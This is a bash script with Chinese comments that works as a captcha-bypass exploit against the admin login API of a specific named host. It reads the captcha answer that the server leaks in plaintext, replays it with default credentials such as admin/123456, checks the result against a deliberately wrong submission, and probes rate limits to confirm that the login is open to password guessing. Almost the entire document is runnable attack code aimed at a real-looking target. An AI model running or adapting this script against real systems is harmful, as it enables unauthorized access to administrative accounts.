#!/usr/bin/env bash
# 后台登录 /v1/captcha 验证码答案明文下发 → 回填即越验证码，进入口令校验
# 用法: ./admin_captcha_plaintext_bypass.sh https://admin-xzp-api.theblockbeats.cn admin 123456
# 铁律: 全程 --noproxy '*' 直连；key 必须整串（$2y$10$...）回传，勿被 shell 展开
set -u
H=${1:?host, e.g. https://admin-xzp-api.theblockbeats.cn}
U=${2:-admin}
P=${3:-123456}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

echo "== [0] 指纹：取码端点是否可达 =="
curl -sk --noproxy '*' -A "$UA" -X POST "$H/v1/captcha" -H 'Content-Length: 0' \
     -D - -o /tmp/cap.json -w '\nHTTP %{http_code}\n' | head -20
cat /tmp/cap.json; echo

# 提取 value / key（用 python 解析，避免 sed 对 $ 的处理问题）
VALUE=$(python3 -c 'import json,sys;d=json.load(open("/tmp/cap.json"));print(d["data"]["value"])')
KEY=$(python3 -c 'import json,sys;d=json.load(open("/tmp/cap.json"));print(d["data"]["key"])')
echo "== [1] 服务端下发的验证码答案 value=$VALUE =="
echo "== [1] key=$KEY =="

if [ -z "$VALUE" ] || [ -z "$KEY" ]; then
  echo "[!] 响应里没有 value/key —— 目标不可达、走了代理或被改写，先排查网络/代理"
  exit 1
fi

# 用 python 组装 JSON，确保 $2y$10$ 原样进入 body
python3 - "$H" "$U" "$P" "$VALUE" "$KEY" <<'PY' > /tmp/login_body.json
import json,sys
h,u,p,code,key = sys.argv[1:6]
print(json.dumps({"username":u,"password":p,"code":code,"key":key,"google_code":"","mode":"none"}))
PY

echo "== [2] 用服务端答案回填登录（期望：越验证码，返回口令类错误）=="
curl -sk --noproxy '*' -A "$UA" -X POST "$H/v1/login" \
     -H 'Content-Type: application/json' --data-binary @/tmp/login_body.json \
     -D - -o /tmp/login_resp.json -w '\nHTTP %{http_code}\n' | head -20
cat /tmp/login_resp.json; echo

echo "== [3] 正负对照：故意发错 code/key（期望：验证码错误）=="
python3 - "$H" "$U" "$P" <<'PY' > /tmp/login_bad.json
import json,sys
h,u,p = sys.argv[1:4]
print(json.dumps({"username":u,"password":p,"code":"zzzz",
                  "key":"$2y$10$0000000000000000000000000000000000000000000000000000",
                  "google_code":"","mode":"none"}))
PY
curl -sk --noproxy '*' -A "$UA" -X POST "$H/v1/login" \
     -H 'Content-Type: application/json' --data-binary @/tmp/login_bad.json ; echo

echo "== [4] 频控探测：连续 3 次取码，间隔 3s =="
for i in 1 2 3; do
  curl -sk --noproxy '*' -A "$UA" -X POST "$H/v1/captcha" -H 'Content-Length: 0' -w ' [HTTP %{http_code}]\n'
  sleep 3
done

echo
echo "判据：步骤2 返回『用户名或密码错误』= 验证码已过（攻击面成立）；"
echo "      返回『验证码错误』= 未过（检查 key 是否被 shell 展开/是否跨次混用）；"
echo "      步骤3 也应返回『验证码错误』，二者文案不同才构成有效对照。"
